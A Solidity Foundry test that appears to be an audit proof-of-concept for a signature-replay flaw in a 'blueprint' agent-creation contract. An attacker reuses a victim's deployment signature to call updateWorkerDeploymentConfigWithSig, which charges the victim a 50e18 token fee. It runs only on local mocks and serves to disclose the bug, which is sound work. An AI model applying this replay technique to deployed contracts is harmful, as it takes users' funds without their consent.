// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9103_L08b2b3_r4 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address victim;
    uint256 constant VICTIM_PK = 0xA11CE;
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        victim = vm.addr(VICTIM_PK);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
        mockToken.mint(attacker, 1000e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _setup();

        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = keccak256("victim project");
        string memory proposal = "proposal";
        string memory serverURL = "app.crestal.network";

        // Victim signs deployment digest (normal action)
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Victim creates agent themselves (normal action, pays 100e18)
        vm.prank(victim);
        bytes32 reqId = blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), serverURL, address(mockToken), sig
        );

        // Worker picks up so config update is allowed
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);

        uint256 victimBalBefore = mockToken.balanceOf(victim);

        // Attacker replays the same signature in updateWorkerDeploymentConfigWithSig
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, proposal, sig);

        uint256 victimBalAfter = mockToken.balanceOf(victim);

        // Victim paid 50e18 update cost without intending to
        assertTrue(victimBalBefore - victimBalAfter >= 50e18, "no replay theft");
    }
}
